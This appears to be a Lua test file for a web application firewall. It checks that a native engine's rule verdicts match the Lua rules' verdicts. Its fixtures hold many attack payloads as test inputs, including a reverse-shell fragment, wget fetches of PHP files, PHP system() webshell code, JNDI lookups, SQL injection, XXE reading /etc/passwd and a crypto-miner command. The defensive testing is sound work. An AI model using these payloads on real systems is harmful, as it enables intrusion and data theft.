-- Tests for cfm_waf_native_request.lua: the rules on a request and its body's start, one
-- call to cfm-edge's engine (cfm_waf_request_v1) at check()'s start and one comparison
-- with the Lua's own answers at its end. The engine here is a Lua function behind the
-- same C structs: what it is given, what each of its answers counts as, the lines, and
-- that the Lua's verdict is the same whatever it says. What the two answer on one
-- request is cfm_waf_native_twins_test.lua's.

local logged, now = {}, 1000
_G.ngx = {
  now           = function() return now end,
  decode_base64 = function(s) return s:find("^PD9waHAg") and "<?php system($_GET[1]);?>"
    or s:find("TzoxMjM6ImEi", 1, true) and 'O:123:"a"'
    or s:find("^d2dldCAtTyBh") and "wget -O a.php http://a.gr/x.txt" or nil end,
  log           = function(_, ...) logged[#logged + 1] = table.concat({ ... }) end,
  ERR           = 0, WARN = 1, INFO = 2,
  ctx           = {},
  var           = {},
  re            = { find = function() end, match = function() end },
}

package.path = "configs/lua/?.lua;" .. package.path
local ffi = require("ffi")
local waf = require("cfm_waf")
local req = require("cfm_waf_native_request")
local det = require("cfm_waf_detectors")
local util = require("cfm_waf_util")
-- the live config: get_config() returns a copy
local cfg
for i = 1, 20 do
  local name, v = debug.getupvalue(req.init, i)
  if name == "CFG" then cfg = v end
end
-- the rules ship at native: the first half of this file is about the comparison
for id in pairs(cfg.native_source) do cfg.native_source[id] = "shadow" end

local fails = 0
local function check(cond, msg)
  if cond then return end
  fails = fails + 1
  io.stderr:write("FAIL: " .. msg .. "\n")
end

-- ── Without the engine's symbols (an older cfm-edge, this LuaJIT) ────────────
do
  local c = { uri = "/", args = "rest_route=/gravitysmtp/v1/tests/mock-data", method = "GET", ip = "192.0.2.1", headers = {} }
  local _, r = waf.check(c)
  check(r and r:find("^WAF_CVE:CVE_2026_4020") and next(req._sum, "window") == nil and #logged == 1
    and logged[1]:find("spared=- kept=- not_run=104,336,410,413,602,612", 1, true),
    "no symbol: the Lua's answer, nothing counted, and which rules nobody runs: " .. tostring(logged[1]))
  logged[1] = nil
end

local IDS = { 101, 102, 103, 201, 202, 302, 306, 308, 310, 312, 313, 314, 315, 316, 317, 320, 321, 332, 335,
              411, 603, 604, 607, 608, 609, 613, 801, 10012, 10023, 10032,
              301, 303, 304, 305, 307, 309, 318, 319, 322, 323, 324, 325, 326, 327, 328, 330, 331, 334, 601, 605, 606,
              701, 702, 329, 333, 440, 530, 10004, 10005, 10006, 10007, 10008, 10009, 10010, 10011, 10013, 10017,
              10018, 10019, 10020, 10025, 10026, 10029, 10030, 10034, 10036, 10037, 10042, 10043,
              10001, 10002, 10003, 10014, 10016, 10021, 10022, 10024, 10027, 10028, 10031, 10033, 10038, 10039, 10040, 10041, 10044, 338, 339, 10045,
              337, 418, 419, 420, 501, 502, 510, 511, 512, 531 }
table.sort(IDS)
-- not the rules without a Lua twin (req.ALONE): the last part of this file is about them
local NAME = req.MODE
for _, id in ipairs(IDS) do
  check(waf.rule_id_for(NAME[id]) == id and cfg[NAME[id]] ~= nil, "rule " .. id .. "'s mode: " .. tostring(NAME[id]))
end
local function set_only(ids)
  for k in pairs(waf.get_config()) do if k:find("^rule_") then waf.set_rule(k, "disabled") end end
  for _, id in ipairs(ids) do waf.set_rule(NAME[id], "logonly") end
end

-- The engine: `say` is its next answer { hits = { { id, tag, value } }, nr = {}, ret = n }
local say, got, calls = {}, nil, 0
local keep -- its memory
local function str(s) return s.data ~= nil and ffi.string(s.data, s.len) or nil end
local function engine(r, i, o)
  calls = calls + 1
  got = { r = r, size = i.size, out = o.size, max = i.max_headers, method = str(i.method), uri = str(i.uri),
          raw = str(i.raw_uri), query = str(i.query), host = str(i.host), cookie = str(i.cookie),
          body = str(i.body), budget = tonumber(i.body_budget), flags = i.body_flags, reserved = i.reserved,
          read = tonumber(i.body_read), client = str(i.client), peer = str(i.peer), facts = str(i.facts),
          who = i.client_flags, reserved2 = i.reserved2 }
  if say.ret then return say.ret end
  if say.raise then error(say.raise) end
  local hits, nr = say.hits or {}, say.nr or {}
  keep = { h = ffi.new("cfm_waf_hit_t[?]", #hits + 1), n = ffi.new("uint32_t[?]", #nr + 1), hits }
  for n, h in ipairs(hits) do
    local c = keep.h[n - 1]
    c.id, c.tag.data, c.tag.len = h[1], h[2], #h[2]
    if h[3] then c.value.data, c.value.len = h[3], #h[3] end
    c.number = h[4] or 0
  end
  for n, id in ipairs(nr) do keep.n[n - 1] = id end
  o.hits, o.unread, o.hit, o.unread_id = #hits, #nr, keep.h, keep.n
  return #hits + #nr
end
-- 2 of the rules without a twin (their mode is disabled there): not a word of them
local function all_loaded(set, len, id) return req.ALONE[id] and 2 or (set == nil and len == 0) and 1 or 0 end
-- a request of 10013's, and the engine's word of it
local function E(headers) return { uri = "/", args = "rest_route=/gravitysmtp/v1/tests/mock-data", headers = headers } end
local MOCK = { 10013, "MOCK_DATA", "" }
-- the engine's count of a login: `rate_says` when set, else one more each time
local rated, rate_says = {}, nil
local function rate(rule, kind, kind_len, client, client_len, window)
  local key = rule .. " " .. kind:sub(1, kind_len) .. " " .. client:sub(1, client_len) .. " " .. window
  rated[key], rated.n = (rated[key] or 0) + 1, (rated.n or 0) + 1
  return rate_says or rated[key]
end
-- which addresses are a trusted proxy's; the counters' dictionary
local sip = require("cfm_selfip")
local PROXY = "172.70.1.1"
sip.is_trusted_proxy = function(ip) return ip == PROXY end
local dict
local function new_dict()
  local v = {}
  return { incr = function(_, k, by) if not v[k] then return nil, "not found" end v[k] = v[k] + by return v[k] end,
           add = function(_, k, x) if v[k] then return false, "exists" end v[k] = x return true end,
           get = function(_, k) return v[k] end, set = function(_, k, x) v[k] = x return true end }
end
local function fresh(loaded)
  local of = loaded
  if of then loaded = function(set, len, id) return req.ALONE[id] and 2 or of(set, len, id) end end
  req._set(engine, loaded or all_loaded, function() return "the request" end, rate)
  rated, dict = {}, new_dict()
  calls, now = 0, now + 60000 -- a window and a minute no other case used
end
local function ask(c, answer)
  say = answer or {}
  c.method, c.args, c.ip, c.shdict = c.method or "GET", c.args or "", c.ip or "192.0.2.1", c.shdict or dict
  c.headers = c.headers or {}
  return waf.check(c)
end
local function lines(what, from)
  local out = {}
  for i = (from or 0) + 1, #logged do if logged[i]:find(what, 1, true) then out[#out + 1] = logged[i] end end
  return out
end

-- ── What the engine is given ─────────────────────────────────────────────────
do
  fresh()
  set_only(IDS)
  ask({ uri = "/a", args = "x=1", raw_uri = "/%61?x=1", host = "a.gr", cookie = "c=d", method = "HEAD" })
  check(got.r == "the request" and got.method == "HEAD" and got.uri == "/a" and got.raw == "/%61?x=1"
    and got.query == "x=1" and got.host == "a.gr" and got.cookie == "c=d", "the request's strings")
  check(got.size == ffi.sizeof("cfm_waf_request_t") and got.out == ffi.sizeof("cfm_waf_answer_t"), "the structs' sizes")
  check(got.max == 1000, "as many header lines as the Lua reads: " .. got.max)
  for v, want in pairs({ [0] = 1000, [5] = 100, [2000] = 2000 }) do
    local was = cfg.max_header_lines
    cfg.max_header_lines = v
    ask({ uri = "/a" })
    check(got.max == want, "max_header_lines = " .. v .. ": " .. got.max)
    cfg.max_header_lines = was
  end
  -- the panel's gate passes no raw_uri, and an empty value is one
  check(got.raw == nil and got.host == nil and got.query == "" and got.cookie == "", "not said is NULL, empty is empty")
  -- the body, and as much of it as the Lua's own texts take
  check(got.body == "" and got.budget == 2048, "no body: " .. tostring(got.body) .. ", " .. got.budget)
  for ct, want in pairs({ ["application/json"] = 32768, ["application/x-www-form-urlencoded"] = 8192,
                           ["text/csv"] = 2048 }) do
    ask({ uri = "/a", method = "POST", body = "a\0b", headers = { ["content-type"] = ct } })
    check(got.body == "a\0b" and got.budget == want and got.budget == util.body_budget({ ["content-type"] = ct }),
      "the body as " .. ct .. ": " .. got.budget)
  end
  -- what cfm.lua did with a body it did not give, and how much of one it reads
  for want, c in pairs({ [0] = {}, [2] = { body_unread = true }, [4] = { no_body_length = true } }) do
    c.uri, c.method = "/a", "POST"
    ask(c)
    check(got.flags == want and got.reserved == 0 and got.read == 32768 and got.read == det.BODY_CUT,
      "the body's flags: " .. got.flags .. ", want " .. want .. "; read " .. got.read)
  end
  -- who the client is, and cfm_body's line as it came
  ask({ uri = "/a", ip = PROXY, peer = "172.70.2.2", body_facts_line = "enc=mp a" })
  check(got.client == PROXY and got.peer == "172.70.2.2" and got.who == 1 and got.facts == "enc=mp a" and got.reserved2 == 0,
    "the client is a proxy: " .. tostring(got.client) .. ", " .. got.who)
  ask({ uri = "/a" })
  check(got.client == "192.0.2.1" and got.peer == nil and got.who == 0 and got.facts == nil, "a client of its own")
  -- where the proxies' addresses cannot be read nobody is one: 337's twin still knows a Worker's
  local was = sip.is_trusted_proxy
  sip.is_trusted_proxy = function() return nil end
  fresh()
  ask({ uri = "/a", ip = PROXY, peer = PROXY })
  check(got.client == PROXY and got.peer == PROXY and got.who == 0, "no list of proxies: no proxy")
  set_only({ 337 })
  ask({ uri = "/a", ip = "2a06:98c0:3600::103", peer = PROXY }, { hits = { { 337, "WORKER", "" } } })
  check(req._sum[337] and req._sum[337].agree == 1 and got.client == "2a06:98c0:3600::103", "no list of proxies: a Worker")
  set_only(IDS)
  sip.is_trusted_proxy = was
  fresh()
end

-- ── Each rule's answer against its twin's ────────────────────────────────────
local BROWSER = "Mozilla/5.0 (X11) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36"
local VIEW = { accept = "text/html", ["user-agent"] = BROWSER }
local HIT = { -- a request the twin hits, the engine's tag, value and number, the twin's tag
  [102] = { { uri = "/" .. ("a"):rep(801) }, "SEG", "", "SEG_801", 801 },
  [103] = { { uri = "/b", raw_uri = "/a/../b" }, "RAW_PATH", "/a/../b", "RAW_PATH" },
  [201] = { { uri = "/x", headers = { ["user-agent"] = "sqlmap/1" } }, "UA_SQLMAP", "sqlmap", "UA_SQLMAP:score=99", 0 },
  [202] = { { uri = "/", headers = { ["user-agent"] = '"Mozilla' } }, "QUOTED", '"', "QUOTED" },
  [308] = { { uri = "/", headers = { ["x-a"] = "() { :; }; echo" } }, "SHELLSHOCK_HDR", "x-a", "SHELLSHOCK_HDR:x-a" },
  [321] = { { uri = "/", headers = { ["x-real-ip"] = "1'" } }, "PROXY_HDR_SQLI_X_REAL_IP", "'", "PROXY_HDR_SQLI:x-real-ip" },
  [411] = { { uri = "/x.php", method = "POST", headers = { ["content-length"] = "0" } }, "PING", ".php", "PING" },
  [603] = { { uri = "/", headers = { proxy = "a" } }, "HEADER_HTTPOXY", "", "HEADER_HTTPOXY" },
  [604] = { { uri = "/", headers = { ["content-type"] = "text/html; charset=utf-7" } }, "CT_CHARSET_BYPASS", "utf-7",
            "CT_CHARSET_BYPASS:utf-7" },
  [607] = { { uri = "/", method = "TRACE" }, "TRACE", "trace", "TRACE" },
  [608] = { { uri = "/", headers = { ["content-length"] = "1", ["transfer-encoding"] = "chunked" } }, "CL_AND_TE", "", "CL_AND_TE" },
  [609] = { { uri = "/", headers = { ["x-a"] = ("a"):rep(20000) } }, "FLOOD", "", "FLOOD:20007", 20007 },
  [613] = { { uri = "/", headers = { ["content-type"] = { "a/b", "c/d" } } }, "CT_REPEATED", "", "CT_REPEATED" },
  [10012] = { { uri = "/", headers = { ["x-wcpay-platform-checkout-user"] = "1" } }, "PLATFORM_CHECKOUT_HDR", "",
              "PLATFORM_CHECKOUT_HDR" },
  [10023] = { { uri = "/", headers = { ["user-agent"] = "php2shell-1" } }, "TOOL_UA", "php2shell-", "TOOL_UA" },
  [10032] = { { uri = "/", headers = { authorization = "Basic " .. ("a"):rep(9000) } }, "BASIC_OVERSIZE", "", "BASIC_OVERSIZE:len=9006", 9006 },
}
for id, t in pairs({ -- the query's: the engine's tag is the twin's
  [101] = { "f=../../a", "TRAVERSAL" }, [302] = { "q=%3Cscript%3E", "XSS" }, [306] = { "a=O:8:%22stdClass%22", "SER_O_PLAIN" },
  [310] = { "cmd=whoami", "CMD_CMD" }, [312] = { "a=1;wget+x", "PAY_SEMI_CMD" }, [313] = { "a=1|wget", "PAY_PIPE_WGET" },
  [314] = { "a=1|curl", "PAY_PIPE_CURL" }, [315] = { "a=1|bash", "PAY_PIPE_BASH" }, [316] = { "a=1|sh%20", "PAY_PIPE_SH" },
  [317] = { "a=`id`", "PAY_BACKTICK" }, [320] = { "a=${jndi:x}", "RCE" }, [332] = { "a=system($_GET[1])", "SUPERGLOBAL" },
  [335] = { "f=/etc/passwd", "LFI_ABS" }, [801] = { "debug=1", "DBG_DEBUG" },
  [338] = { "a=d2dldCAtTyBhLnBocCBodHRwOi8vYS5nci94LnR4dA==", "NESTED_SHELL_FETCH_TO_EXEC" },
  [339] = { "c=id+2>%261", "PAY_REDIR_STDOUT" },
  [10045] = { "p=customizer", "TOKEN" },
}) do HIT[id] = { { uri = "/x", args = t[1] }, t[2], "", t[2] } end
-- the query's and the body's
local FORM = { ["content-type"] = "application/x-www-form-urlencoded" }
for id, t in pairs({
  [301] = { "a=1' or 1=1", "SQLI" }, [303] = { "a[__proto__]=1", "JS_PROTO_PROTO" }, [305] = { "f=php://input", "WRAP_PHP" },
  [309] = { "a=1 and sleep(5)", "SQLI_LEXICAL" }, [318] = { "GLOBALS[a]=1", "globals" },
  [319] = { "a=1 union all select 1", "SQLI_UNION_VARIANT" }, [322] = { "c=bash -i >& /dev/tcp/1", "BASH_TCP" },
  [323] = { "c=crontab -e", "CRONTAB_EDIT" }, [324] = { "c=insmod /tmp/x", "INSMOD_TMP" },
  [325] = { "c=certutil.exe -urlcache", "CERTUTIL_URLCACHE" }, [326] = { "a=rO0ABXNy", "B64_PREFIX" },
  [327] = { "c=xmrig -o x", "XMRIG_O" }, [328] = { "a=${jndi:ldap://x", "JNDI" },
  [331] = { "c=;echo a > x.php", "REDIRECT_TO_EXEC" }, [334] = { "a=/*!50000select", "EXEC_COMMENT" }, [601] = { "a=\1", "CTRL_CHARS" },
  [605] = { "a=%0d%0aSet-Cookie:x", "CRLF_URL_ENCODED" }, [606] = { "a=1 GET /a HTTP/1.1", "SMUG_GET" },
  [701] = { "u=gopher://x", "SSRF_GOPHER" }, [702] = { "u=https://x.ngrok.io/", "NGROK" },
}) do HIT[id] = { { uri = "/x", args = t[1] }, t[2], "", t[2] } end
HIT[304] = { { uri = "/x", method = "POST", headers = FORM, body = "a=PD9waHAgc3lzdGVtKCRfR0VUWzFdKTs/Pg==" }, "B64_SUPERGLOBAL", "", "B64_SUPERGLOBAL" }
HIT[307] = { { uri = "/x", method = "POST", body = '<!DOCTYPE a [<!ENTITY b SYSTEM "file:///etc/passwd">]>' }, "XXE_SYSTEM", "", "XXE_SYSTEM+EXTERNAL", 1 }
HIT[330] = { { uri = "/x", method = "POST", headers = FORM, body = "a=<script>alert(1)</script>" }, "SCRIPT_TAG", "", "SCRIPT_TAG" }
local function copy(t)
  local c = {}
  for k, v in pairs(t) do c[k] = v end
  return c
end

-- the request as a whole: { request, the engine's tag, value, the twin's tag, number }
do
  local AJAX, LOGIN = "/wp-admin/admin-ajax.php", "wordpress_logged_in_ab=1"
  local function get(uri, args, cookie, headers) return { uri = uri, args = args, cookie = cookie, headers = headers } end
  local function post(uri, body, h)
    h = h or {}
    h["content-type"] = "application/x-www-form-urlencoded"
    return { uri = uri, method = "POST", body = body, headers = h }
  end
  for id, t in pairs({
    [329] = { get("/x.php", "a=O:4:%22a"), "PLAIN" }, [333] = { get("/x", "a=xTzoxMjM6ImEi", LOGIN), "BASE64" },
    [440] = { get("/wp-content/plugins/q.php", "task=download&url=ftp://b/b"), "DOWNLOAD" },
    [530] = { get("/shop/", "add-to-cart=99", nil, { host = "a.gr" }), "NO_REFERER" },
    [10004] = { get("/", "", "litespeed_role=1"), "ROLE_COOKIE" },
    [10005] = { get(AJAX, "action=revslider_show_image&img=../x"), "LFI" },
    [10006] = { get("/", "", nil, { ["user-agent"] = "w3 total cache" }), "UA_TOKEN_LEAK" },
    [10007] = { get("/", "page=postman_email_log"), "EMAIL_LOG" },
    [10008] = { post(AJAX, "action=fusion_get_widget_markup&render_logics=PD9waHAgeCgp"), "RCE" },
    [10009] = { post("/kirki-forgot-password", "username=admin&email=a@b.gr"), "FORGOT_PASSWORD" },
    [10010] = { post("/", "gform_unique_id=../c.pht&page=x"), "TRAVERSAL_PHTML" },
    [10013] = { get("/", "rest_route=/gravitysmtp/v1/tests/mock-data"), "MOCK_DATA" },
    [10017] = { get("/", "pagename=.."), "ARG" },
    [10018] = { post("/wp-login.php", "trp-edit-translation=preview&action=retrievepassword"), "LOSTPASSWORD" },
    [10019] = { get(AJAX, "action=trp_get_translations_regular&string_ids[]=1"), "STRING_IDS" },
    [10025] = { get("/", "", "pys_utm_content=%3Cframe%2F%3E"), "COOKIE_MARKUP" },
    [10026] = { { uri = "/a", raw_uri = "/a/<b/onx=>" }, "PATH_MARKUP" },
    [10030] = { get("/user/register", "a[%23pre_render]=exec"), "PRE_RENDER" },
    [10036] = { get(AJAX, "action=sneeit_articles_pagination&callback=fopen"), "PAGINATION" },
    [10037] = { get("/api/v1/users", "public=true"), "SEF" },
    [10042] = { { uri = "/", method = "POST", args = "rest_route=batch/v1", body_unread = true,
                  headers = { ["content-type"] = "application/json", ["content-length"] = "40000" } }, "OVERSIZE" },
  }) do HIT[id] = { t[1], t[2], "", t[3] or t[2] } end
  HIT[10010][1].args = "gf_page=upload"
  for id, t in pairs({ -- these as cfm-edge's own cases have them (waf_native_requests.tsv)
    [10011] = { get("/", "&_method[]=POST&rest_route=batch%2Fv1&Requests[a][path]x=%2F%2F%2f", nil,
                    { ["content-length"] = "0" }), "DESYNC" },
    [10029] = { get("/", "t___x[e%76%61l]=%30%3c"), "EVAL_ARG" },
    [10034] = { post(AJAX, "action=rocket_beacon&rocket_beacon_nonce=ab&url=https://", { ["content-length"] = "200" }), "OVERSIZE" },
    [10043] = { get("/ajax/renderx/y", "text=1&x=((1).(2)^1)(3)"), "PAYLOAD" },
  }) do HIT[id] = { t[1], t[2], "", t[2] } end
  -- uploads and multipart bodies; { a part's name, its file's name, its content }
  local function parts(uri, args, list)
    local b = {}
    for _, p in ipairs(list) do
      b[#b + 1] = "--x\r\nContent-Disposition: form-data" .. (p[1] and '; name="' .. p[1] .. '"' or "")
        .. (p[2] and '; filename="' .. p[2] .. '"' or "") .. "\r\n\r\n" .. p[3] .. "\r\n"
    end
    b = table.concat(b) .. "--x--\r\n"
    return { uri = uri, args = args, method = "POST", body = b,
             headers = { ["content-type"] = "multipart/form-data; boundary=x", ["content-length"] = tostring(#b) } }
  end
  local function json(uri, body)
    return { uri = uri, method = "POST", body = body,
             headers = { ["content-type"] = "application/json", ["content-length"] = tostring(#body) } }
  end
  local CART = '{"cartItem":{"product_option":{"custom_options":[{"file_info":{"base64_encoded_data":"R0"}}]}}}'
  for id, t in pairs({
    [10001] = { post("/wp-content/plugins/simple-file-list/ee-file-engine.php", "eeFileAction=Rename|a.php"), "RENAME_TO_PHP" },
    [10002] = { parts("/index.php", "option=com_jce", { { "task", nil, "profiles.import" }, { "f", "a.php", "" } }), "PROFILE_IMPORT" },
    [10003] = { parts(AJAX, "", { { "action", nil, "nf_fu_upload" }, { "image_jpg", nil, "../a" } }), "TRAVERSAL" },
    [10014] = { parts("/", "option=com_sppagebuilder&task=asset.uploadFont", { { "f", "a.php", "" } }), "PHP_FILENAME" },
    [10016] = { parts(AJAX, "", { { "action", nil, "elementor_pro_forms_send_form" }, { "f", "a.phtml", "" } }), "UPLOAD_PHP" },
    [10021] = { parts("/", "", { { "a" .. ("["):rep(33), nil, "1" } }), "NESTING" },
    [10022] = { { uri = "/", method = "POST", no_body_length = true,
                  headers = { ["content-type"] = "multipart/form-data; boundary=x" } }, "NO_CL" },
    [10024] = { parts("/", "", { { "PHP_SESSION_UPLOAD_PROGRESS", nil, "1" } }), "NO_REFERER" },
    [10027] = { json("/rest/V1/guest-carts/a/items", CART), "FILE_INFO" },
    [10028] = { json("/rest/V1/orders", CART), "FILE_INFO_ELSEWHERE" },
    [10031] = { post("/", "aa\15\1SCRIPT_FILENAMEb"), "FCGI_PARAMS" },
    [10033] = { parts("/", "", { { nil, nil, ("y"):rep(10) } }), "GARBLED_STOP_SMALL", "GARBLED_STOP_SMALL:rest=10", 10 },
    [10038] = { json("/rest/V1/guest-carts/a/estimate", '{"address":{"sourceData":1}}'), "SOURCE_DATA" },
    [10039] = { parts("/customer/address_file/upload", "", { { "a", "sess_a", "x" } }), "SESSION_FILE" },
    [10040] = { parts("/", "", { { "a", "sess_a", 'x|O:3:"abc":0:{}' } }), "OTHER_ROUTE" },
    [10041] = { parts("/customer/address_file/upload", "", { { "a", "a.txt", 'x|O:3:"abc":0:{}' } }), "SESSION_OBJECT" },
    [10044] = { parts(AJAX, "", { { "action", nil, "add_custom_font" }, { "f", "a.zip", "" } }), "ANON" },
  }) do HIT[id] = { t[1], t[2], "", t[3] or t[2], t[4] } end
  local function facts(line)
    local c = post("/", "a=1")
    c.body_facts_line, c.body_facts = line, det.parse_body_facts(line)
    return c
  end
  local function rpc(name) return { uri = "/xmlrpc.php", method = "POST", headers = {},
    body = "<methodCall><methodName>" .. name .. "</methodName></methodCall>" } end
  -- the engine's tag, the twin's words, the number
  for id, t in pairs({
    [337] = { { uri = "/", ip = PROXY, peer = PROXY, headers = { ["cf-worker"] = "a.dev" } }, "NOCLIENT", "NOCLIENT:CFW", 1 },
    [418] = { (facts("enc=mp n=1 past=1 pm=1 F:a:.jpg:image/jpeg:other:70000!php_tag+past_php_tag+sg_get+past_sg_get")), "X" },
    [419] = { (facts("enc=mp n=1 F:a:.php:image/jpeg:jpeg:70000~mm")), "DISGUISE" },
    [420] = { (facts("enc=mp n=1 glued=1 F:a:.jpg:image/jpeg:jpeg:70000")), "GLUED" },
    [501] = { post("/wp-login.php", "log=a&pwd=b"), "AUTH_WP_LOGIN" },
    [502] = { { uri = "/wp-login.php", method = "HEAD", headers = VIEW }, "AUTH_WP_LOGIN_HEAD", "AUTH_WP_LOGIN_HEAD:COUNTS" },
    [510] = { rpc("system.multicall"), "AUTH_WP_XMLRPC_MULTICALL" },
    [511] = { rpc("pingback.ping"), "AUTH_WP_XMLRPC_PINGBACK", "AUTH_WP_XMLRPC_PINGBACK:REAL", 1 },
    [512] = { rpc("wp.getUsersBlogs"), "AUTH_WP_XMLRPC_POST_BURST" },
    [531] = { { uri = "/", args = "add_to_wishlist=9", headers = { ["user-agent"] = "Mozilla/5.0 musical_ly" } }, "NO_REFERER",
              "NO_REFERER+IN_APP", 1 },
  }) do HIT[id] = { t[1], t[2], "", t[3] or t[2], t[4] } end
  HIT[418][2] = det.detect_body_facts_past(HIT[418][1].body_facts, "/", "")
  HIT[418][4] = HIT[418][2]
  HIT[10020] = { copy(HIT[10018][1]), "LOSTPASSWORD", "", "LOSTPASSWORD" }
  HIT[10020][1].cookie = LOGIN
end
local function counts(id)
  local c, out = req._sum[id] or {}, {}
  for _, k in ipairs({ "agree", "other_tag", "lua_only", "native_only", "nr", "not_run", "decided" }) do
    if c[k] then out[#out + 1] = k .. c[k] end
  end
  return table.concat(out, " ")
end
local POSTED = {}
for _, id in ipairs({ 10001, 10002, 10003, 10014, 10016, 10021, 10024, 10031, 10033, 10044 }) do POSTED[id] = true end
for id, t in pairs(HIT) do
  local other
  -- 613 is read only where 604 runs
  if id == 613 then other = 604 end
  -- and 333 is never stronger than 329
  if id == 333 then other = 329 end
  -- the engine names the header here, and any will do
  local renamed = id == 308 or id == 321
  local clean = { uri = "/a", headers = {} }
  -- these run on a POST with a body only
  if id == 304 or id == 307 or id == 330 or POSTED[id] then clean.method, clean.body = "POST", "a=1" end
  -- and 337 where the connection's address is known, 418 to 420 where cfm_body said something
  if id == 337 then clean.peer = "192.0.2.1" end
  if id >= 418 and id <= 420 then
    clean = copy(HIT[id][1])
    clean.body_facts_line = "enc=mp n=1 F:a:.jpg:image/jpeg:jpeg:700"
    clean.body_facts = det.parse_body_facts(clean.body_facts_line)
  end
  -- the first of those that count is no hit yet
  local first = (id == 501 or id == 502 or id == 512) and "none" or "logonly"
  local function one(c, answer)
    fresh()
    set_only({ id, other or nil })
    local n = #logged
    local _, _, _, r = ask(copy(c), answer) -- the action
    local l = lines("kind=waf_parity rule=" .. id .. " ", n)
    return counts(id), #l, r, l[1]
  end
  local s = "rule " .. id
  local c, n, r = one(t[1], { hits = { { id, t[2], t[3], t[5] } } })
  check(c == "agree1" and n == 0 and (r or "none") == first and req._sum.clean == nil and req._sum.asked == 1,
    s .. ", agree: " .. c .. ", " .. n .. " lines, " .. tostring(r))
  local line
  c, n, r, line = one(t[1], {})
  check(c == "lua_only1" and n == 1 and line:find("rule=" .. id .. " lua=" .. t[4] .. " native=- ", 1, true),
    s .. ", only the Lua: " .. c .. " " .. tostring(line))
  c, n, r, line = one(clean, { hits = { { id, t[2], t[3], t[5] } } })
  check(c == "native_only1" and n == 1 and r == nil and line:find("lua=- native=" .. t[4] .. " ", 1, true),
    s .. ", only the engine: " .. c .. " " .. tostring(line))
  c, n, r, line = one(t[1], { hits = { { id, "OTHER", "other" } } })
  if renamed then check(c == "agree1" and n == 0, s .. ", another header's name: " .. c)
  else check(c == "other_tag1" and n == 1, s .. ", another tag: " .. c) end
  c, n = one(t[1], { nr = { id } })
  check(c == "nr1" and n == 0, s .. ", not reported: " .. c)
  c, n = one(clean, {})
  check(c == "" and n == 0 and req._sum.clean == 1, s .. ", neither: " .. c)
  -- the twin switched off: it has no answer, and the engine's is no disagreement
  fresh()
  set_only({})
  -- 312 to 317 are one function, which runs at any mode: they are compared
  local always = id >= 312 and id <= 317
  local _, _, _, act = ask(copy(t[1]), { hits = { { id, t[2], t[3], t[5] } } })
  check(act == nil and counts(id) == (always and "agree1" or "not_run1"), s .. ", its twin off: " .. counts(id))
  ask(copy(t[1]), {})
  check(always and counts(id) == "agree1 lua_only1" or counts(id) == "not_run1" and req._sum.clean == 1,
    s .. ", off and no hit: " .. counts(id))
  -- a vhost's exclude: the twin ran, so the two are compared
  fresh()
  set_only({ id, id == 613 and 604 or id == 333 and 329 or nil })
  local _, reason = ask(setmetatable({ skip_rule_ids = { [id] = true } }, { __index = copy(t[1]) }),
    { hits = { { id, t[2], t[3], t[5] } } })
  check((reason == nil or id == 613) and counts(id) == "agree1", s .. ", excluded: " .. counts(id))
end

-- ── The Lua's verdict is the Lua's ───────────────────────────────────────────
do
  set_only({})
  waf.set_rule(NAME[10013], "block")
  waf.set_rule(NAME[10037], "block")
  for _, a in ipairs({ {}, { hits = { MOCK } }, { nr = IDS }, { ret = -1 }, { ret = -2 }, { ret = -3 },
                       { raise = "boom" } }) do
    fresh()
    local hit, r, _, action = ask(E(), a)
    check(hit and r == "WAF_CVE:CVE_2026_4020:GRAVITY_SMTP:MOCK_DATA" and action == "block", "a block stays one: " .. tostring(r))
    hit, r = ask({ uri = "/a" }, a)
    check(not hit and r == nil, "a pass stays one: " .. tostring(r))
  end
  -- 603 blocks and the check ends: 10037 and the query's rules have no answer on this request
  fresh()
  waf.set_rule(NAME[603], "block")
  ask({ uri = "/api/v1/users", args = "public=true", headers = { proxy = "a" } },
    { hits = { { 10037, "SEF", "" }, { 603, "HEADER_HTTPOXY", "" } } })
  check(counts(603) == "agree1" and counts(10037) == "not_run1", "after a block: " .. counts(603) .. ", " .. counts(10037))
  for id = 312, 317 do
    fresh()
    ask({ uri = "/a", headers = { proxy = "a" } }, { hits = { { 603, "HEADER_HTTPOXY", "" }, { id, "PAY_X", "" } } })
    check(counts(603) == "agree1" and counts(id) == "not_run1", id .. " after a block: " .. counts(id))
  end
end

-- ── What stays in the Lua: 201's threshold, how much of a path 103 reads ─────
do
  local was, len = cfg.bad_ua_min_score, cfg.uri_scan_len
  set_only({ 201 })
  for _, c in ipairs({ { 4, 4, "lua=- native=UA_X:score=4 " }, { 5, 4 }, { 5, 0, "native=UA_X:score=99 " }, { "x", 4, "score=4 " } }) do
    cfg.bad_ua_min_score = c[1]
    fresh()
    local n = #logged
    ask({ uri = "/a", headers = { ["user-agent"] = BROWSER } }, { hits = { { 201, "UA_X", "", c[2] } } })
    local l = lines("kind=waf_parity rule=201", n)
    check(c[3] and l[1] and l[1]:find(c[3], 1, true) or not c[3] and #l == 0 and req._sum.clean == 1,
      "a score of " .. c[2] .. " at " .. c[1] .. ": " .. tostring(l[1]))
  end
  cfg.bad_ua_min_score = was
  set_only({ 103 })
  cfg.uri_scan_len = 4096
  fresh()
  ask({ uri = "/b", raw_uri = "/a/../b" }, {})
  check(calls == 1 and counts(103) == "" and req._sum.clean == 1, "103 at another limit: " .. counts(103))
  cfg.uri_scan_len = len
  -- at another limit the rules whose twin reads it are asked, not compared, and named under off=
  local max = cfg.max_scan_len
  set_only({ 101, 312, 603 })
  local BY_LINE = "101,103,301,302,303,304,305,306,307,309,318,319,320,322,323,324,"
    .. "325,326,327,328,329,330,331,332,333,334,335,339,530,531,601,605,606,701,702,"
    .. "10011,10017,10018,10019,10020,10029,10030,10034,10036,10042,10043,10044,10045"
  local BY_ARGS = "301,303,304,305,306,307,309,310,312,313,314,315,316,317,318,319,322,"
    .. "323,324,325,326,327,328,330,331,334,335,339,510,511,512,601,605,606,701,702,801,"
    .. "10001,10002,10003,10005,10006,10008,10009,10014,10016"
  local BOTH = "101,103,301,302,303,304,305,306,307,309,310,312,313,314,315,316,317,318,319,320,"
    .. "322,323,324,325,326,327,328,329,330,331,332,333,334,335,339,510,511,512,530,531,601,605,606,701,702,801,"
    .. "10001,10002,10003,10005,10006,10008,10009,10011,10014,10016,10017,10018,10019,10020,10029,10030,"
    .. "10034,10036,10042,10043,10044,10045"
  for _, c in ipairs({ { 4096, max, 61, BY_LINE, "", "lua_only1" }, { len, 1024, 63, BY_ARGS, "lua_only1", "" },
